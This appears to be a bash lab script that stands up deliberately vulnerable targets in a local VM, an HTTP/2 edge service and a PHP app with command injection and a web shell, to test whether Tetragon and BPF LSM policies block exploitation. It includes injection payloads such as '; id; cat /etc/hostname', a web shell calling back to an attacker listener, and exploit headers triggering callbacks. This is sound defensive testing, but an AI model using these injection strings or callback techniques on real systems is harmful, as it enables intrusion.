#!/usr/bin/env bash
# Copyright 2026 Under Protection
# SPDX-License-Identifier: AGPL-3.0-only
#
# Laboratório da base protegida (S-0053, critério de aceitação 5): um exploit de rede contra a borda que vira
# execução de comando, com e sem base. Roda numa VM Colima própria, ligada só durante o teste.
#
#   lab.sh up                  # sobe a VM (2 CPUs, 3 GiB) e o alvo vuln-edge
#   lab.sh fase sem-base       # o exploit abre shell e conecta no atacante
#   lab.sh fase monitor        # Tetragon com as políticas da suíte em monitor: tudo passa, tudo é registrado
#   lab.sh fase enforce        # Tetragon em enforce (base provisória): shell e conexão barrados
#   lab.sh fase upatch         # as upatches do Shirudo carregadas como BPF LSM (sem a cadeia assinada): EPERM
#   lab.sh fase legado         # servidor web legado (PHP com injeção de comando e web shell), sem e com as upatches
#   lab.sh stop                # desliga a VM (mantém o disco para a próxima rodada)
#   lab.sh down                # desliga e apaga a VM
#
# LAB_HOME guarda a VM fora do repositório (padrão: DevMobile/lab-protected-base no mesmo disco).
set -euo pipefail
here=$(cd "$(dirname "$0")" && pwd)
repo=$(cd "$here/../../../.." && pwd)
LAB_HOME=${LAB_HOME:-$(cd "$repo/../.." && pwd)/lab-protected-base}
export COLIMA_HOME="$LAB_HOME/c"  # curto: o socket do ssh do Lima tem limite de 104 caracteres
P=pb
TETRAGON_IMAGE=${TETRAGON_IMAGE:-quay.io/cilium/tetragon:v1.6.0}
res="$here/results"; mkdir -p "$res"

vm() { colima ssh -p "$P" -- "$@"; }
dk() { DOCKER_HOST="unix://$COLIMA_HOME/$P/docker.sock" docker "$@"; }
log() { printf '\n== %s\n' "$*" | tee -a "$res/run.log"; }

up() {
  mkdir -p "$COLIMA_HOME"
  colima status -p "$P" >/dev/null 2>&1 || colima start -p "$P" --activate=false --cpu 2 --memory 3 --disk 20 \
    --vm-type vz --mount "$repo:w" --runtime docker
  (cd "$here/vuln-edge" && CGO_ENABLED=0 GOOS=linux GOARCH=arm64 go build -trimpath -o envoy .)
  dk build -q -t possessio-lab/vuln-edge "$here/vuln-edge" >/dev/null
  dk network inspect pblab >/dev/null 2>&1 || dk network create pblab >/dev/null
  edge
}

edge() { # (re)cria o alvo; depois de um Sigkill do enforce o contêiner morre e precisa voltar
  # Os destinos do callback vêm daqui, nunca do pedido: o atacante escuta na VM, fora das redes permitidas; o par é o
  # contêiner pb-par da rede do Docker (nome resolvido pelo DNS do Docker).
  dk rm -f vuln-edge >/dev/null 2>&1 || true
  ip=$(vm ip -4 -o addr show dev eth0 | awk '{print $4}' | cut -d/ -f1)
  dk run -d --name vuln-edge --network pblab -p 18080:8080 -e "LAB_ATTACKER=$ip:4444" -e LAB_PEER=pb-par:5555 \
    possessio-lab/vuln-edge >/dev/null
  for _ in 1 2 3 4 5 6 7 8 9 10; do vm curl -s --max-time 1 --http2-prior-knowledge http://127.0.0.1:18080/ >/dev/null 2>&1 && return 0; sleep 1; done
  echo "lab: vuln-edge não respondeu" >&2; return 1
}

tetragon_off() { dk rm -f tetragon >/dev/null 2>&1 || true; vm sudo rm -rf /var/run/tetragon /etc/tetragon; }

tetragon_on() { # $1 = monitor|enforce; políticas standalone da suíte com o marcador trocado como o install.sh faz
  tetragon_off
  ip=$(vm ip -4 -o addr show dev eth0 | awk '{print $4}' | cut -d/ -f1)
  vm sudo mkdir -p /etc/tetragon/tetragon.tp.d /var/run/tetragon
  for f in "$repo"/deploy/hardening/tetragon/standalone/"$1"/possessio-envoy-*.yaml; do
    b=$(basename "$f")
    vm sudo sh -c "sed 's|- \"POSSESSIO_EGRESS_ALLOW\"|- \"127.0.0.0/8\"\n                - \"172.16.0.0/12\"|' '$f' > /etc/tetragon/tetragon.tp.d/$b"
  done
  dk run -d --name tetragon --pid=host --cgroupns=host --privileged \
    -v /sys/kernel/btf/vmlinux:/var/lib/tetragon/btf:ro -v /var/run/tetragon:/var/run/tetragon \
    -v /etc/tetragon/tetragon.tp.d:/etc/tetragon/tetragon.tp.d:ro "$TETRAGON_IMAGE" \
    /usr/bin/tetragon --tracing-policy-dir /etc/tetragon/tetragon.tp.d --export-filename /var/run/tetragon/tetragon.log >/dev/null
  for _ in $(seq 1 60); do grep -q 'Listening for events' <<<"$(dk logs tetragon 2>&1)" && break; sleep 2; done
  sleep 3
  dk exec tetragon tetra tracingpolicy list 2>&1 | tee -a "$res/run.log"
  echo "atacante escuta em $ip:4444 (fora das redes permitidas)" | tee -a "$res/run.log"
}

upatch_off() { vm sudo sh -c 'rm -rf /sys/fs/bpf/possessio-edge-* /sys/fs/bpf/possessio-legacy-*' 2>/dev/null || true; }

upatch_on() { # mesma fonte das upatches do Shirudo, compilada e anexada como BPF LSM comum (sem a cadeia assinada)
  upatch_off
  vm grep -qw bpf /sys/kernel/security/lsm || { echo "lab: o kernel da VM não tem bpf na lista de LSMs (lsm=...,bpf no boot); rode: lab.sh lsm-bpf" >&2; return 1; }
  vm sudo sh -c "cd '$repo/deploy/hardening/shirudo' && b=\$(mktemp -d) && bpftool btf dump file /sys/kernel/btf/vmlinux format c > \$b/vmlinux.h \
    && for u in possessio-edge-exec possessio-edge-egress; do clang -O2 -g -target bpf -D__TARGET_ARCH_arm64 -I\$b -c \$u.bpf.c -o \$b/\$u.o \
    && bpftool prog loadall \$b/\$u.o /sys/fs/bpf/\$u autoattach || exit 1; done && bpftool prog show | grep -A1 possessio_edge"
}

lsm_bpf() { # liga o BPF LSM no boot da VM (Ubuntu): acrescenta bpf à lista de LSMs e reinicia
  vm sudo sh -c 'apt-get -qq update && DEBIAN_FRONTEND=noninteractive apt-get -qq install -y clang llvm libbpf-dev linux-tools-common "linux-tools-$(uname -r)" >/dev/null'
  vm sudo sh -c 'cur=$(cat /sys/kernel/security/lsm); printf "GRUB_CMDLINE_LINUX_DEFAULT=\"\$GRUB_CMDLINE_LINUX_DEFAULT lsm=%s,bpf\"\n" "$cur" > /etc/default/grub.d/99-possessio-bpf.cfg && update-grub 2>/dev/null'
  colima restart -p "$P"
  vm cat /sys/kernel/security/lsm; echo
}

legacy_on() { # upatches do legado com a lista do laboratório: shell e ping liberados (a função legítima usa os dois),
  # só o loopback e as redes do Docker como destino (o atacante fica no endereço da VM, que seria a internet)
  upatch_off
  vm grep -qw bpf /sys/kernel/security/lsm || { echo "lab: rode lab.sh lsm-bpf" >&2; return 1; }
  vm sudo sh -c "cd '$repo/deploy/hardening/shirudo' && b=\$(mktemp -d) && bpftool btf dump file /sys/kernel/btf/vmlinux format c > \$b/vmlinux.h \
    && clang -O2 -g -target bpf -D__TARGET_ARCH_arm64 -I\$b -DPOSSESSIO_LEGACY_EXEC_ALLOW='{ \"dash\", \"ping\" }' \
       -c possessio-legacy-web-exec.bpf.c -o \$b/x.o && bpftool prog loadall \$b/x.o /sys/fs/bpf/possessio-legacy-web-exec autoattach \
    && clang -O2 -g -target bpf -D__TARGET_ARCH_arm64 -I\$b -DPOSSESSIO_LEGACY_EGRESS_NO_PRIVATE -DPOSSESSIO_LEGACY_EGRESS_EXTRA='{ {0xac100000, 12} }' \
       -c possessio-legacy-web-egress.bpf.c -o \$b/e.o && bpftool prog loadall \$b/e.o /sys/fs/bpf/possessio-legacy-web-egress autoattach \
    && bpftool prog show | grep -A1 possessio_legacy"
}

legacy() { # sobe o alvo legado e ataca: injeção de comando (id, download) e web shell conectando no atacante
  dk build -q -t possessio-lab/vuln-legacy "$here/vuln-legacy" >/dev/null
  dk rm -f vuln-legacy >/dev/null 2>&1 || true
  dk run -d --name vuln-legacy --network pblab -p 18081:80 possessio-lab/vuln-legacy >/dev/null
  for _ in $(seq 1 15); do vm curl -s --max-time 1 http://127.0.0.1:18081/ping.php >/dev/null 2>&1 && break; sleep 1; done
  ip=$(vm ip -4 -o addr show dev eth0 | awk '{print $4}' | cut -d/ -f1)
  q() { vm curl -s --max-time 8 -G "http://127.0.0.1:18081/$1" --data-urlencode "$2" 2>&1 | sed "s/^/  $3: /" | tee -a "$res/run.log"; }
  q ping.php 'ip=127.0.0.1' 'uso legítimo (ping)'
  q ping.php 'ip=127.0.0.1; id; cat /etc/hostname' 'injeção (id)'
  q ping.php "ip=127.0.0.1; php -r 'echo 1+1;'" 'injeção (interpretador)'
  vm sh -c "rm -f /tmp/cb; timeout 8 python3 -c 'import socket;s=socket.socket();s.setsockopt(1,2,1);s.bind((\"0.0.0.0\",4444));s.listen(1);c,a=s.accept();print(\"de\",a[0],c.recv(200).decode().strip())' > /tmp/cb 2>/dev/null & sleep 1"
  q shell.php "h=$ip" 'web shell -> atacante'
  sleep 2; echo "  o atacante recebeu: $(vm cat /tmp/cb)" | tee -a "$res/run.log"
  dk rm -f pb-par >/dev/null 2>&1 || true
  dk run -d --name pb-par --network pblab alpine:3.22 sh -c 'nc -l -p 4444' >/dev/null
  sleep 1; par=$(dk inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' pb-par)
  q shell.php "h=$par" 'controle: web shell -> par permitido'
  sleep 1; echo "  controle: o par recebeu: $(dk logs pb-par 2>&1)" | tee -a "$res/run.log"; dk rm -f pb-par >/dev/null
  echo "-- vuln-legacy: $(dk inspect -f '{{.State.Status}}' vuln-legacy)" | tee -a "$res/run.log"
}

attack() { # um pedido HTTP/2 com os dois cabeçalhos do exploit (cenários fixos); o atacante escuta fora das redes permitidas
  ip=$(vm ip -4 -o addr show dev eth0 | awk '{print $4}' | cut -d/ -f1)
  vm sh -c "rm -f /tmp/cb; timeout 8 python3 -c 'import socket;s=socket.socket();s.setsockopt(1,2,1);s.bind((\"0.0.0.0\",4444));s.listen(1);c,a=s.accept();print(\"de\",a[0],c.recv(200).decode().strip())' > /tmp/cb 2>/dev/null & sleep 1
    curl -s --max-time 6 --http2-prior-knowledge -H 'x-h2-debug: 1' -H 'x-h2-callback: atacante' http://127.0.0.1:18080/ ; echo \"curl rc=\$?\"
    sleep 2; echo '-- o atacante recebeu:'; cat /tmp/cb; echo '--'" 2>&1 | tee -a "$res/run.log"
  echo "-- vuln-edge: $(dk inspect -f '{{.State.Status}} exit={{.State.ExitCode}}' vuln-edge)" | tee -a "$res/run.log"
}

control() { # controle: com a base ligada, a borda ainda fala com um par permitido (rede do Docker)
  dk rm -f pb-par >/dev/null 2>&1 || true
  dk run -d --name pb-par --network pblab alpine:3.22 sh -c 'nc -l -p 5555' >/dev/null
  sleep 1
  vm curl -s --max-time 6 --http2-prior-knowledge -H "x-h2-callback: par" http://127.0.0.1:18080/ 2>&1 | sed 's/^/  controle: /' | tee -a "$res/run.log"
  sleep 1; echo "  controle: o par recebeu: $(dk logs pb-par 2>&1)" | tee -a "$res/run.log"; dk rm -f pb-par >/dev/null
}

events() { # só os eventos das políticas da suíte: política, binário, ação, destino
  vm sudo cat /var/run/tetragon/tetragon.log | python3 -c '
import json, sys
for l in sys.stdin:
    k = json.loads(l).get("process_kprobe")
    if not k or not k.get("policy_name", "").startswith("possessio-"): continue
    dst = ""
    for a in k.get("args", []):
        if "sock_arg" in a: dst = "%s:%s" % (a["sock_arg"].get("daddr"), a["sock_arg"].get("dport"))
        if "linux_binprm_arg" in a: dst = "exec " + a["linux_binprm_arg"].get("path", "")
    print("  evento:", k["policy_name"], k["process"]["binary"], k.get("action", ""), dst)' | sort | uniq -c | tee -a "$res/run.log"
}

fase() {
  case "$1" in
    sem-base) log "fase sem base"; tetragon_off; upatch_off; edge; attack ;;
    monitor) log "fase base provisória em monitor"; upatch_off; tetragon_on monitor; edge; attack; events ;;
    enforce) log "fase base provisória em enforce"; upatch_off; tetragon_on enforce; edge; attack; events; edge; control ;;
    upatch) log "fase upatches (lógica do Shirudo como BPF LSM)"; tetragon_off; edge; upatch_on; attack; control; upatch_off ;;
    legado) log "fase legado sem base"; tetragon_off; upatch_off; legacy
      log "fase legado com as upatches do legado (lógica do Shirudo como BPF LSM)"; legacy_on; legacy; upatch_off
      dk rm -f vuln-legacy >/dev/null ;;
    *) echo "fase: sem-base|monitor|enforce|upatch|legado" >&2; exit 2 ;;
  esac
}

down() { tetragon_off 2>/dev/null || true; colima delete -f -p "$P"; }

case "${1:-}" in
  up) up ;; fase) fase "${2:-}" ;; lsm-bpf) lsm_bpf ;; down) down ;; stop) tetragon_off 2>/dev/null || true; colima stop -p "$P" ;;
  todas) up; fase sem-base; fase monitor; fase enforce ;;
  *) sed -n '5,17p' "$0" | sed 's/^# \{0,1\}//'; exit 2 ;;
esac
